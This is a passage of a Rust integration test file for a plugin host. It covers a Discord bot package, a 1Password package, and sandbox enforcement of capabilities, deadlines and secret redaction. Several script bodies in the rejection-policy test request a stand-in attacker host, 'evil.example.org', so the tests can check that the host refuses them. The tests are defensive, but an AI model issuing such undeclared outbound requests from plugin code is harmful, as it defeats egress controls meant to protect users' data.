use cairn_contracts::EventKind;
use common::run_fixture::*;
use common::{AgentFixture, PluginStoreFixture as _, ProjectFixture};

use crate::common;

use axum::{
    Json, Router,
    body::Body,
    extract::State,
    http::{HeaderMap, StatusCode},
    response::IntoResponse,
};
use cairn_installation::{
    config::{MAIN_AGENT_ID, now},
    plugins::{
        capabilities,
        connections::{self, Connection},
        registry, runtime, scope, socket, work,
    },
    service::Service,
    validation::text,
};
use cairn_plugin_api::Manifest;
use cairn_plugin_host::{Denied, Host, InvocationError, Session};
use serde_json::{Value, json};
use std::{
    path::PathBuf,
    sync::{
        Arc,
        atomic::{AtomicUsize, Ordering},
    },
    time::Duration,
};
use tempfile::TempDir;
use tokio::sync::Mutex;

fn worker() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_cairn"))
}

#[tokio::test]
async fn shared_setup_keeps_an_absent_optional_secret_absent() {
    let (_root, s, _agent) = service().await;
    let installed = common::package_install(
        &s,
        &json!({
            "manifest": {
                "id": "shared-app", "name": "Shared app", "version": "1", "apiVersion": 2,
                "capabilities": [],
                "settings": [
                    { "key": "clientId", "title": "Client ID", "type": "string", "required": true },
                    { "key": "clientSecret", "title": "Client secret", "type": "secret" }
                ],
                "setup": { "steps": [{
                    "id": "app", "kind": "settings", "title": "App", "shared": true,
                    "settings": ["clientId", "clientSecret"]
                }] }
            },
            "source": "return {}"
        }),
    )
    .await
    .unwrap();
    common::package_approve(&s, "shared-app", "1", text(&installed, "digest"))
        .await
        .unwrap();
    let original = common::save_plugin(
        &s,
        "shared-app",
        &json!({
            "name": "Original", "settings": { "clientId": "public-client" }, "enabled": false
        }),
        None,
    )
    .await
    .unwrap();
    let copy = common::save_plugin(
        &s,
        "shared-app",
        &json!({
            "name": "Copy", "sharedFrom": original["id"], "enabled": false,
            "secrets": { "clientSecret": "synthetic-draft-secret" }
        }),
        None,
    )
    .await
    .unwrap();
    assert_eq!(copy["settings"]["clientId"], "public-client");
    assert_eq!(copy["secretKeys"], json!([]));
    let saved = s
        .vault
        .get(&connections::secrets_key(text(&copy, "id")))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(saved["fields"], json!({}));
    assert!(!copy.to_string().contains("synthetic-draft-secret"));
}

async fn service() -> (TempDir, Arc<Service>, Value) {
    let root = TempDir::new().unwrap();
    std::fs::create_dir_all(root.path().join("home")).unwrap();
    let mut config = common::config(root.path());
    config.runner_url = "http://runner:4311".into();
    let s = Service::new(config).await.unwrap();
    common::relay_fixture::claimed(&s).await.unwrap();
    s.plugins.use_worker(worker());
    let agent = s
        .agent_fixture(
            json!({
                "name": "Discord agent",
                "access": { "projects": [], "skills": [], "mcps": [], "installation": false },
            }),
            None,
        )
        .await
        .unwrap();
    (root, s, agent)
}

async fn fixture() -> (TempDir, Arc<Service>, Connection) {
    let (root, s, agent) = service().await;
    let connection = common::save_plugin(
        &s,
        "discord",
        &json!({
            "name": "Test Discord",
            "settings": { "guildId": "100", "channelId": "200", "botName": "Cairn" },
            "userIds": ["300"],
            "agentId": agent["id"],
            "projectId": null,
            "maxMessagesPerHour": 2,
            "enabled": true,
            "token": "synthetic_discord_token",
        }),
        None,
    )
    .await
    .unwrap();
    (root, s, serde_json::from_value(connection).unwrap())
}

fn message(id: &str, author: &str, content: &str) -> Value {
    json!({
        "id": id,
        "guild_id": "100",
        "channel_id": "200",
        "content": content,
        "author": { "id": author, "username": "sarah", "global_name": "Sarah", "bot": false },
        "mentions": [{ "id": "400" }],
    })
}

/// Feeds one Gateway dispatch to the Discord package's transport worker, after READY
/// and the given threads under the channel, as Discord would. Returns whether a
/// person's message was queued for the package (access requests are not).
async fn gateway(
    s: &Service,
    connection: &Connection,
    threads: &[&str],
    name: &str,
    data: Value,
) -> cairn_installation::error::Result<bool> {
    let mut session = session(s, "discord").await;
    let (link, _commands) = socket::Link::channel();
    let mut frames = vec![(
        "READY",
        json!({ "session_id": "synthetic_session", "user": { "id": "400", "username": "Cairn", "bot": true } }),
    )];
    for thread in threads {
        frames.push((
            "THREAD_CREATE",
            json!({ "id": thread, "guild_id": "100", "parent_id": "200" }),
        ));
    }
    frames.push((name, data));
    let start = json!({ "type": "start", "settings": connection.settings });
    let result = async {
        socket::deliver(s, connection, &mut session, &link, start).await?;
        let personal = || async {
            let events = common::plugin_events(&s.store).await?;
            cairn_installation::error::Result::Ok(
                events
                    .iter()
                    .filter(|event| event["authorId"].is_string())
                    .count(),
            )
        };
        let mut queued = false;
        for (sequence, (name, data)) in frames.into_iter().enumerate() {
            let before = personal().await?;
            let frame = json!({ "op": 0, "s": sequence + 1, "t": name, "d": data });
            let event = json!({ "type": "message", "text": frame.to_string() });
            socket::deliver(s, connection, &mut session, &link, event).await?;
            queued = personal().await? > before;
        }
        Ok(queued)
    }
    .await;
    session.stop().await;
    result
}

async fn accept(
    s: &Service,
    connection: &Connection,
    value: Value,
) -> cairn_installation::error::Result<bool> {
    gateway(s, connection, &[], "MESSAGE_CREATE", value).await
}

async fn accept_in(
    s: &Service,
    connection: &Connection,
    threads: &[&str],
    value: Value,
) -> cairn_installation::error::Result<bool> {
    gateway(s, connection, threads, "MESSAGE_CREATE", value).await
}

async fn interact(
    s: &Service,
    connection: &Connection,
    threads: &[&str],
    value: Value,
) -> cairn_installation::error::Result<bool> {
    gateway(s, connection, threads, "INTERACTION_CREATE", value).await
}

/// What a handler acts for: here, the Discord package handling `event`.
fn context(connection: &Connection, event: &Value) -> capabilities::Context {
    capabilities::Context {
        management: None,
        connection: connection.clone(),
        manifest: registry::builtin("discord").unwrap().manifest,
        package_digest: None,
        event: event.clone(),
        link: None,
        draft: None,
    }
}

async fn session(s: &Service, plugin: &str) -> Session {
    let package = registry::active(s, plugin).await.unwrap();
    package_session(s, &package).await
}

async fn package_session(s: &Service, package: &registry::Package) -> Session {
    s.plugins
        .host
        .start(&worker(), &package.manifest, &package.source)
        .await
        .unwrap()
}

/// A fake Discord (and status API): records every call and answers like the real one.
#[derive(Default)]
struct Mock {
    requests: Mutex<Vec<Call>>,
    /// Statuses for the next message posts, consumed first to last.
    statuses: Mutex<Vec<u16>>,
    thread_status: AtomicUsize,
}

struct Call {
    method: String,
    path: String,
    headers: HeaderMap,
    body: Value,
}

impl Mock {
    async fn posts(&self, path: &str) -> Vec<Value> {
        self.requests
            .lock()
            .await
            .iter()
            .filter(|call| call.method == "POST" && call.path == path)
            .map(|call| call.body.clone())
            .collect()
    }

    async fn called(&self, method: &str, prefix: &str) -> usize {
        self.requests
            .lock()
            .await
            .iter()
            .filter(|call| call.method == method && call.path.starts_with(prefix))
            .count()
    }
}

const PNG: &[u8] = b"\x89PNG\r\n\x1a\nsynthetic";

async fn record(
    State(mock): State<Arc<Mock>>,
    method: axum::http::Method,
    uri: axum::http::Uri,
    headers: HeaderMap,
    body: axum::body::Bytes,
) -> axum::response::Response {
    let path = uri.path().to_owned();
    let parsed = serde_json::from_slice(&body)
        .unwrap_or_else(|_| Value::String(String::from_utf8_lossy(&body).into_owned()));
    let posting = method == "POST" && path.ends_with("/messages");
    mock.requests.lock().await.push(Call {
        method: method.to_string(),
        path: path.clone(),
        headers,
        body: parsed,
    });
    if posting {
        let mut statuses = mock.statuses.lock().await;
        if !statuses.is_empty() {
            let status = StatusCode::from_u16(statuses.remove(0)).unwrap();
            if status != StatusCode::TOO_MANY_REQUESTS {
                return status.into_response();
            }
            return (status, Json(json!({ "retry_after": 1 }))).into_response();
        }
        let count = mock.requests.lock().await.len();
        return Json(json!({ "id": format!("{}", 9000 + count) })).into_response();
    }
    if let Some(source) = path.strip_suffix("/threads") {
        let status = mock.thread_status.load(Ordering::SeqCst);
        if status != 0 {
            return StatusCode::from_u16(status as u16).unwrap().into_response();
        }
        // Like Discord, a thread started from a message reuses the message's ID.
        let id = source.rsplit('/').next().unwrap();
        return Json(json!({ "id": id })).into_response();
    }
    if path.starts_with("/attachments/") {
        return PNG.into_response();
    }
    if path == "/v1/redirect" {
        return (
            StatusCode::FOUND,
            [("location", "http://127.0.0.1:9/elsewhere")],
        )
            .into_response();
    }
    Json(json!({ "id": "600" })).into_response()
}

async fn mock(s: &Service) -> (Arc<Mock>, tokio::task::JoinHandle<()>) {
    let mock = Arc::new(Mock::default());
    let app = Router::new().fallback(record).with_state(mock.clone());
    let (origin, server) = common::serve_locally(app).await;
    s.plugins.route_http_to(Some(origin));
    (mock, server)
}

#[tokio::test]
async fn worker_sessions_enforce_capabilities_deadlines_and_keep_state() {
    let host = Host::default();
    let onepassword = registry::builtin("onepassword").unwrap();
    let value = host
        .invoke(
            &worker(),
            &onepassword.manifest,
            &onepassword.source,
            "command",
            json!({
                "command": "read",
                "arguments": { "account": "a1", "reference": "op://vault/item/field" },
                "instances": [{ "id": "a1", "name": "Production" }],
            }),
            |method, input| async move {
                // The script names the secret; the host injects its value into `op`.
                assert_eq!(method, "exec.run");
                assert_eq!(input["program"], "op");
                assert_eq!(input["instance"], "a1");
                assert_eq!(
                    input["env"]["OP_SERVICE_ACCOUNT_TOKEN"],
                    json!({ "secret": "token" })
                );
                assert_eq!(
                    input["args"],
                    json!(["read", "--no-newline", "op://vault/item/field"])
                );
                Ok(json!({ "status": 0, "stdout": "synthetic_secret", "stderr": "" }))
            },
        )
        .await
        .unwrap();
    assert_eq!(value, "synthetic_secret");
    // A package's own message reaches people; other script errors never do.
    let error = host
        .invoke(
            &worker(),
            &onepassword.manifest,
            &onepassword.source,
            "command",
            json!({
                "command": "vaults",
                "arguments": { "account": "a2" },
                "instances": [{ "id": "a1", "name": "Production" }],
            }),
            |_, _| async { unreachable!() },
        )
        .await
        .unwrap_err();
    assert_eq!(
        error,
        InvocationError::Rejected("This 1Password account is not authorized.".into())
    );

    let calls = AtomicUsize::new(0);
    let error = host
        .invoke(
            &worker(),
            &onepassword.manifest,
            "return { command = function(input) return cairn.call('native.execute', input) end }",
            "command",
            Value::Null,
            |_, _| {
                calls.fetch_add(1, Ordering::SeqCst);
                async { Ok(Value::Null) }
            },
        )
        .await
        .unwrap_err();
    assert_eq!(calls.load(Ordering::SeqCst), 0);
    assert!(
        matches!(error, InvocationError::Failed(ref message) if message.contains("capability"))
    );
    let error = host
        .invoke(
            &worker(),
            &onepassword.manifest,
            "return { command = function(input) error(input.secret) end }",
            "command",
            json!({ "secret": "synthetic_secret" }),
            |_, _| async { unreachable!() },
        )
        .await
        .unwrap_err();
    assert_eq!(
        error,
        InvocationError::Failed("Plugin execution failed.".into())
    );
    let mut incompatible = onepassword.manifest.clone();
    incompatible.api_version += 1;
    assert!(
        host.start(&worker(), &incompatible, &onepassword.source)
            .await
            .is_err()
    );

    let manifest: Manifest = serde_json::from_value(json!({
        "id": "probe", "name": "Probe", "version": "1", "apiVersion": 2, "capabilities": ["storage"]
    }))
    .unwrap();
    let mut session = host
        .start(
            &worker(),
            &manifest,
            "local count = 0 return { tick = function() count += 1 return count end, ask = function() local ok, code = pcall(cairn.storage.get, 'x') return tostring(code) end }",
        )
        .await
        .unwrap();
    for expected in [1, 2] {
        let value = session
            .dispatch("tick", Value::Null, |_, _| async { unreachable!() })
            .await
            .unwrap();
        assert_eq!(value, expected);
    }
    let value = session
        .dispatch("ask", Value::Null, |_, _| async {
            Err(Denied("forbidden"))
        })
        .await
        .unwrap();
    assert!(value.as_str().unwrap().contains("forbidden"));
    assert!(session.alive());
    session.stop().await;

    // A stuck handler ends its worker and releases the slot, even if it catches interrupts.
    let host = Host::with_limits(1, Duration::from_millis(300));
    let mut stuck = host
        .start(
            &worker(),
            &manifest,
            "return { spin = function() while true do pcall(function() while true do end end) end end }",
        )
        .await
        .unwrap();
    let started = std::time::Instant::now();
    // Either the worker's interrupt or the host's deadline ends it, never the script.
    let error = stuck
        .dispatch("spin", Value::Null, |_, _| async { unreachable!() })
        .await
        .unwrap_err();
    assert!(
        matches!(error, InvocationError::Failed(ref message) if message.contains("deadline") || message.contains("failed")),
        "{error}"
    );
    assert!(started.elapsed() < Duration::from_secs(2));
    stuck.stop().await;
    let mut next = host
        .start(
            &worker(),
            &manifest,
            "return { ok = function() return true end }",
        )
        .await
        .unwrap();
    assert_eq!(
        next.dispatch("ok", Value::Null, |_, _| async { unreachable!() })
            .await
            .unwrap(),
        true
    );
    next.stop().await;
}

#[tokio::test]
async fn rejected_handlers_keep_filtered_messages_and_leave_the_worker_usable() {
    let host = Host::default();
    let package = registry::builtin("discord").unwrap();
    let mut session = host
        .start(
            &worker(),
            &package.manifest,
            r#"return {
                reject = function(input) cairn.fail(input.message) end,
                fail = function() error("rejected: synthetic_private_detail") end,
                ok = function() return true end,
            }"#,
        )
        .await
        .unwrap();
    let message = format!("rejected: rejected: \n\t{}", "é".repeat(400));
    let expected: String = message
        .chars()
        .filter(|c| !c.is_control())
        .take(300)
        .collect();
    assert_eq!(
        session
            .dispatch("reject", json!({ "message": message }), |_, _| async {
                unreachable!()
            })
            .await,
        Err(InvocationError::Rejected(expected))
    );
    assert!(session.alive());
    assert_eq!(
        session
            .dispatch("fail", Value::Null, |_, _| async { unreachable!() })
            .await,
        Err(InvocationError::Failed("Plugin execution failed.".into()))
    );
    assert!(session.alive());
    assert_eq!(
        session
            .dispatch("ok", Value::Null, |_, _| async { unreachable!() })
            .await
            .unwrap(),
        true
    );
    session.stop().await;
}

#[tokio::test]
async fn handler_presentations_preserve_rejection_and_host_refusal_policies() {
    let (_root, s, connection) = fixture().await;
    let mut package = registry::builtin("discord").unwrap();
    let instance = scope::Scope::Instance(Box::new(connection.clone()));
    let (link, _commands) = socket::Link::channel();
    let rejected = "Review this instance.";
    let refused = "This host is not declared by the plugin.";
    let handler_failed = "The Discord plugin failed while handling test.";
    let socket_failed = "The plugin failed while handling its connection.";
    for (body, handler_error, socket_error, start_message) in [
        (
            "cairn.fail('Review this instance.')",
            (502, rejected),
            (403, rejected),
            "rejected: Review this instance.",
        ),
        (
            "error('rejected: synthetic_private_detail')",
            (502, handler_failed),
            (502, socket_failed),
            "Plugin execution failed.",
        ),
        (
            "local ok = pcall(cairn.http.request, { url = 'https://evil.example.org/' }) error('private')",
            (403, refused),
            (403, refused),
            "Plugin execution failed.",
        ),
        (
            "local ok = pcall(cairn.http.request, { url = 'https://evil.example.org/' }) cairn.fail('Review this instance.')",
            (502, rejected),
            (403, rejected),
            "rejected: Review this instance.",
        ),
    ] {
        package.source = format!("return {{ test = function() {body} end, socket = function() {body} end, start = function() {body} end }}").as_str().into();
        let error = scope::invoke(&s, &package, "test", Value::Null, &instance)
            .await
            .unwrap_err();
        assert_eq!((error.status, error.message.as_str()), handler_error);

        let mut session = package_session(&s, &package).await;
        let error = socket::deliver(
            &s,
            &connection,
            &mut session,
            &link,
            json!({ "type": "start" }),
        )
        .await
        .unwrap_err();
        assert_eq!((error.status, error.message.as_str()), socket_error);
        assert!(session.alive());

        let error = runtime::begin(&s, &connection, &mut session)
            .await
            .unwrap_err();
        assert_eq!(
            error.status, 502,
            "Package start failures remain retryable."
        );
        assert_eq!(error.message, start_message);
        session.stop().await;
    }
}

/// Moves the delivery's next attempt and progress throttle to now.
async fn due(s: &Service) {
    for mut delivery in common::plugin_deliveries(&s.store).await.unwrap() {
        delivery["nextAttemptAt"] = json!(now());
        delivery["progressAt"] = json!(0);
        delivery["questionRetryAt"] = json!({});
        common::put_plugin_delivery(&s.store, delivery)
            .await
            .unwrap();
    }
}

#[tokio::test]
async fn discord_script_runs_a_conversation_in_a_thread_end_to_end() {
    let (root, s, connection) = fixture().await;
    let (mock, server) = mock(&s).await;
    let mut session = session(&s, "discord").await;
    for (id, content) in [("498", "<@400>   "), ("499", "no mention")] {
        let mut value = message(id, "300", content);
        if id == "499" {
            value["mentions"] = json!([]);
        }
        accept(&s, &connection, value).await.unwrap();
    }
    let mut request = message(
        "500",
        "300",
        "<@400> Fix the flaky deploy\nIt fails on main",
    );
    request["attachments"] = json!([{ "url": "https://cdn.discordapp.com/attachments/1/2/shot.png", "filename": "shot.png", "size": 17 }]);
    assert!(accept(&s, &connection, request.clone()).await.unwrap());
    // Replays from the Gateway deduplicate.
    assert!(!accept(&s, &connection, request).await.unwrap());
    runtime::pump(&s, &connection, &mut session).await.unwrap();

    // 👀 on receipt, then a thread named after the request.
    assert_eq!(
        mock.called(
            "PUT",
            "/api/v10/channels/200/messages/500/reactions/%F0%9F%91%80/@me"
        )
        .await,
        1
    );
    let thread = mock
        .posts("/api/v10/channels/200/messages/500/threads")
        .await;
    assert_eq!(
        thread,
        vec![json!({ "name": "Fix the flaky deploy", "auto_archive_duration": 1440 })]
    );
    let deliveries = common::plugin_deliveries(&s.store).await.unwrap();
    assert_eq!(deliveries.len(), 1, "the empty mention starts nothing");
    let delivery = deliveries[0].clone();
    assert_eq!(
        delivery["reply"],
        json!({ "channel": "500", "source": "200", "message": "500", "threaded": true })
    );
    let chat = text(&delivery, "chatId").to_owned();
    let attachment_chat = chat.clone();
    let stored = s
        .store
        .read(move |db| db.attachments(&attachment_chat))
        .await
        .unwrap();
    assert_eq!(
        stored.len(),
        1,
        "the screenshot is attached to the conversation"
    );
    assert_eq!(stored[0].media_type, "image/png");

    // While the agent works: typing, a status message with Stop, then the question.
    let boundary = start_delivery_turn(&s, &delivery).await;
    let run_id = text(&boundary, "id").to_owned();
    s.store
        .event(&run_id, &EventKind::ItemStarted, "", Some(json!({ "item": { "type": "command_execution", "command": "pnpm   test --filter deploy" } })))
        .await
        .unwrap();
    let question = "a".repeat(64);
    s.question_receive(
        &run_id,
        json!({
            "id": question,
            "blocking": true,
            "fields": [{ "id": "0", "title": "Retry the deploy?", "secret": false, "options": [
                { "id": "Yes", "label": "Yes", "description": "" }, { "id": "No", "label": "No", "description": "Leave it" }
            ] }],
        }),
    )
    .await
    .unwrap();
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert!(mock.called("POST", "/api/v10/channels/500/typing").await >= 1);
    let posts = mock.posts("/api/v10/channels/500/messages").await;
    let status = posts
        .iter()
        .find(|post| text(post, "content").starts_with('⏳'))
        .unwrap();
    assert_eq!(status["content"], "⏳ Running a command");
    assert_eq!(
        status["components"][0]["components"][0]["custom_id"],
        format!("stop:{chat}")
    );
    let asked = posts
        .iter()
        .find(|post| text(post, "content").contains("Retry the deploy?"))
        .unwrap();
    let buttons = &asked["components"][0]["components"];
    assert_eq!(buttons[1]["label"], "No");
    let custom = text(&buttons[1], "custom_id").to_owned();

    // A button press is acknowledged by the transport and answers the agent.
    let threads = ["500"];
    let click = json!({
        "id": "800", "token": "synthetic_interaction", "type": 3, "guild_id": "100", "channel_id": "500",
        "member": { "user": { "id": "300", "username": "sarah" } },
        "message": { "id": "9002", "author": { "id": "400" } },
        "data": { "custom_id": custom },
    });
    interact(&s, &connection, &threads, click.clone())
        .await
        .unwrap();
    assert_eq!(
        mock.called(
            "POST",
            "/api/v10/interactions/800/synthetic_interaction/callback"
        )
        .await,
        1
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let question_chat = chat.clone();
    let question_id = question.clone();
    let pending = s
        .store
        .read(move |db| db.question(&question_chat, &question_id))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(pending.status.as_str(), "answering");
    assert!(
        mock.called("PATCH", "/api/v10/channels/500/messages/")
            .await
            >= 1
    );

    // The final answer arrives in the thread with the turn's deliverable attached.
    let artifact = cairn_installation::config::id();
    std::fs::create_dir_all(root.path().join("data/artifacts")).unwrap();
    std::fs::write(
        root.path().join(format!("data/artifacts/{artifact}")),
        "report body",
    )
    .unwrap();
    s.store
        .event(&run_id, &EventKind::Artifact, "Report", Some(json!({ "id": artifact, "name": "report.md", "mediaType": "text/markdown", "size": 11 })))
        .await
        .unwrap();
    let answer = format!("{}{}", "é".repeat(1900), "done");
    complete_turn(&s, &run_id, &answer).await;
    mock.statuses.lock().await.push(429);
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert_eq!(
        common::plugin_deliveries(&s.store).await.unwrap().len(),
        1,
        "rate limited, retried later"
    );
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert!(
        common::plugin_deliveries(&s.store)
            .await
            .unwrap()
            .is_empty()
    );
    assert_eq!(
        common::plugin_activity(&s.store).await.unwrap()[0]["status"],
        "replied"
    );

    let posts = mock.posts("/api/v10/channels/500/messages").await;
    let replies = &posts[posts.len() - 3..];
    assert!(!text(&replies[0], "nonce").is_empty());
    assert_eq!(replies[0]["enforce_nonce"], true);
    assert_eq!(replies[1]["enforce_nonce"], true);
    assert_eq!(
        replies[0]["nonce"], replies[1]["nonce"],
        "the retry reuses its nonce"
    );
    assert!(
        replies[1]["message_reference"].is_null(),
        "threads need no reference"
    );
    assert_eq!(replies[1]["allowed_mentions"]["parse"], json!([]));
    let upload = replies[2].as_str().unwrap();
    assert!(
        upload.contains("filename=\"report.md\"")
            && upload.contains("report body")
            && upload.contains("\"content\":\"done\"")
    );
    let calls = mock.requests.lock().await;
    let multipart = calls
        .iter()
        .find(|call| {
            call.body
                .as_str()
                .is_some_and(|body| body.contains("report body"))
        })
        .unwrap();
    assert!(
        multipart.headers["content-type"]
            .to_str()
            .unwrap()
            .starts_with("multipart/form-data; boundary=")
    );
    assert!(calls.iter().all(|call| {
        call.path.starts_with("/attachments/")
            || call.path.contains("/interactions/")
            || call
                .headers
                .get("authorization")
                .is_some_and(|value| value == "Bot synthetic_discord_token")
    }));
    drop(calls);
    assert_eq!(
        mock.called("DELETE", "/api/v10/channels/500/messages/")
            .await,
        1,
        "the status message is removed"
    );
    assert_eq!(
        mock.called(
            "PUT",
            "/api/v10/channels/200/messages/500/reactions/%E2%9C%85/@me"
        )
        .await,
        1
    );

    // "stop" in the thread cancels the agent's work on the next request.
    let mut follow = message("501", "300", "<@400> also check staging");
    follow["channel_id"] = json!("500");
    assert!(
        accept_in(&s, &connection, &threads, follow.clone())
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert_eq!(
        common::plugin_deliveries(&s.store).await.unwrap()[0]["chatId"],
        chat,
        "same thread, same conversation"
    );
    let mut stop = message("502", "300", "<@400> stop");
    stop["channel_id"] = json!("500");
    accept_in(&s, &connection, &threads, stop.clone())
        .await
        .unwrap();
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    assert_eq!(
        s.conversation_boundary(&chat).await.unwrap()["paused"],
        true
    );
    assert_eq!(
        mock.called(
            "PUT",
            "/api/v10/channels/500/messages/502/reactions/%E2%8F%B9%EF%B8%8F/@me"
        )
        .await,
        1
    );
    session.stop().await;
    server.abort();
}

async fn start_delivery_turn(s: &Service, delivery: &Value) -> Value {
    s.chat_tick(&std::collections::HashSet::new())
        .await
        .unwrap();
    let chat = s
        .conversation_boundary(text(delivery, "chatId"))
        .await
        .unwrap();
    s.store
        .event(
            text(&chat, "id"),
            &EventKind::ChatUser,
            "",
            Some(json!({ "messageId": delivery["id"] })),
        )
        .await
        .unwrap();
    chat
}

async fn complete_turn(s: &Service, run_id: &str, answer: &str) {
    s.store
        .event(
            run_id,
            &EventKind::ItemCompleted,
            answer,
            Some(json!({ "item": { "type": "agent_message", "text": answer } })),
        )
        .await
        .unwrap();
    s.store
        .event(run_id, &EventKind::TurnCompleted, "", None)
        .await
        .unwrap();
}

/// Completes the agent's turn for a delivery with `answer`, as the worker would.
async fn finish_turn(s: &Service, delivery: &Value, answer: &str) {
    let chat = start_delivery_turn(s, delivery).await;
    complete_turn(s, text(&chat, "id"), answer).await;
}

#[tokio::test]
async fn discord_feedback_steers_replies_that_arrive_during_startup() {
    for phase in ["before tick", "queued", "preparing", "stopping"] {
        let (_root, s, connection) = fixture().await;
        let submit = async |id: &str| {
            work::submit(
                &s,
                &context(&connection, &plugin_message(&connection, id)),
                &json!({
                    "text": format!("Message {id}"),
                    "thread": "710",
                    "shared": true,
                    "preferSteer": true,
                }),
            )
            .await
            .unwrap()
        };
        let first = submit("710").await;
        let chat = text(&first, "chatId");
        let tick = async || {
            s.chat_tick(&std::collections::HashSet::new())
                .await
                .unwrap();
        };
        let running = async || {
            s.store
                .change_run(
                    chat,
                    cairn_installation::runs::RunChanges::status(
                        cairn_contracts::RunStatus::Running,
                    ),
                )
                .await
                .unwrap();
        };
        if phase != "before tick" {
            tick().await;
        }
        if matches!(phase, "preparing" | "stopping") {
            running().await;
            common::set_checkpoint(&s.store, chat, json!({ "turnPending": true })).await;
        }
        if phase == "stopping" {
            s.store
                .change_run(
                    chat,
                    cairn_installation::runs::RunChanges::cancel_requested_at(Some(now())),
                )
                .await
                .unwrap();
        }

        let reply = submit("711").await;
        assert_eq!(reply["chatId"], chat);
        let messages = s
            .store
            .read({
                let chat = chat.to_owned();
                move |db| db.messages(&chat)
            })
            .await
            .unwrap();
        assert_eq!(messages[0]["mode"], "queue");
        if phase == "stopping" {
            assert_eq!(messages[1]["mode"], "queue");
            continue;
        }
        assert_eq!(messages[1]["mode"], "steer", "{phase}");
        assert_eq!(messages[1]["status"], "queued");
        if phase == "before tick" {
            tick().await;
        }
        running().await;
        common::set_checkpoint(
            &s.store,
            chat,
            json!({
                "launched": true,
                "launchedTurn": first["messageId"],
            }),
        )
        .await;
        s.chat_acknowledge(chat, text(&first, "messageId"))
            .await
            .unwrap();
        tick().await;
        let path = s
            .config
            .data_dir
            .join("runs")
            .join(chat)
            .join("chat-input/messages.json");
        let inbox: Vec<Value> = serde_json::from_slice(&std::fs::read(path).unwrap()).unwrap();
        assert_eq!(inbox.len(), 1, "{phase}");
        assert_eq!(inbox[0]["id"], reply["messageId"]);
        assert_eq!(inbox[0]["inboxTurn"], first["messageId"]);
    }
}

#[tokio::test]
async fn discord_feedback_keeps_direct_and_nested_replies_on_the_original_turn() {
    let (_root, s, original) = fixture().await;
    let (mock, server) = mock(&s).await;
    let mut setup = common::instance_configuration(&original);
    setup["settings"]["feedbackMode"] = json!(true);
    setup["accessMode"] = json!("everyone");
    setup["maxMessagesPerHour"] = json!(1);
    setup["maxPerPersonPerHour"] = json!(1);
    setup["unlimitedMessages"] = json!(true);
    let saved = common::save_plugin(&s, "discord", &setup, Some(&original.id))
        .await
        .unwrap();
    assert_eq!(saved["settings"]["messageContent"], true);
    let connection = s
        .store
        .plugin_instance(&original.id)
        .await
        .unwrap()
        .unwrap();
    assert!(connection.unlimited_messages);
    let mut session = session(&s, "discord").await;
    let feedback = |id: &str, user: &str, parent: Option<&str>| {
        let mut event = message(id, user, "Feedback");
        event["mentions"] = json!([]);
        if let Some(parent) = parent {
            event["type"] = json!(19);
            event["message_reference"] = json!({ "message_id": parent, "channel_id": "200" });
        }
        event
    };
    assert!(
        accept(&s, &connection, feedback("710", "301", None))
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let first = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    assert_eq!(first["reply"]["channel"], "710");
    let chat = text(&first, "chatId").to_owned();
    start_delivery_turn(&s, &first).await;
    s.store
        .change_run(
            &chat,
            cairn_installation::runs::RunChanges::status(cairn_contracts::RunStatus::Running),
        )
        .await
        .unwrap();
    common::set_checkpoint(
        &s.store,
        &chat,
        json!({ "launched": true, "launchedTurn": first["id"] }),
    )
    .await;
    assert!(
        accept(&s, &connection, feedback("711", "302", Some("710")))
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let messages = s
        .store
        .read({
            let chat = chat.clone();
            move |db| db.messages(&chat)
        })
        .await
        .unwrap();
    assert_eq!(messages.len(), 2);
    assert_eq!(messages[1]["mode"], "steer");
    assert!(text(&messages[0], "text").contains("cairn_workspace.publish_artifact"));

    // Both deliveries have the same final answer. The deterministic nonce lets
    // Discord collapse the two attempts even when they arrive on different ticks.
    s.store
        .event(
            &chat,
            &EventKind::ChatUser,
            "",
            Some(json!({ "messageId": messages[1]["id"], "turnMessageId": first["id"] })),
        )
        .await
        .unwrap();
    complete_turn(&s, &chat, "Thanks for both details").await;
    due(&s).await;
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let replies = mock.posts("/api/v10/channels/710/messages").await;
    assert_eq!(replies.len(), 2);
    assert_eq!(replies[0]["content"], "Thanks for both details");
    assert_eq!(replies[0]["nonce"], replies[1]["nonce"]);
    assert_eq!(replies[1]["enforce_nonce"], true);

    s.store
        .change_run(
            &chat,
            cairn_installation::runs::RunChanges::status(cairn_contracts::RunStatus::Succeeded),
        )
        .await
        .unwrap();
    assert!(
        accept(&s, &connection, feedback("712", "301", Some("711")))
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let messages = s
        .store
        .read({
            let chat = chat.clone();
            move |db| db.messages(&chat)
        })
        .await
        .unwrap();
    assert_eq!(messages.len(), 3);
    assert_eq!(messages[2]["mode"], "queue");
    let nested = common::plugin_deliveries(&s.store).await.unwrap().remove(0);
    assert_eq!(nested["thread"], "710");
    let mut in_thread = feedback("713", "301", None);
    in_thread["channel_id"] = json!("710");
    assert!(
        accept_in(&s, &connection, &["710"], in_thread)
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let linked = common::plugin_activity(&s.store).await.unwrap();
    assert_eq!(linked.len(), 4);
    assert!(linked.iter().all(|activity| activity["chatId"] == chat));
    assert_eq!(
        mock.called("POST", "/api/v10/channels/200/messages/").await,
        1
    );
    assert!(
        accept(&s, &connection, feedback("714", "301", None))
            .await
            .unwrap()
    );
    runtime::pump(&s, &connection, &mut session).await.unwrap();
    let activity = common::plugin_activity(&s.store).await.unwrap();
    assert_eq!(activity.len(), 5);
    assert_eq!(activity.iter().filter(|a| a["chatId"] != chat).count(), 1);
    let mut capped = common::instance_configuration(&connection);
    capped["unlimitedMessages"] = json!(false);
    common::save_plugin(&s, "discord", &capped, Some(&original.id))
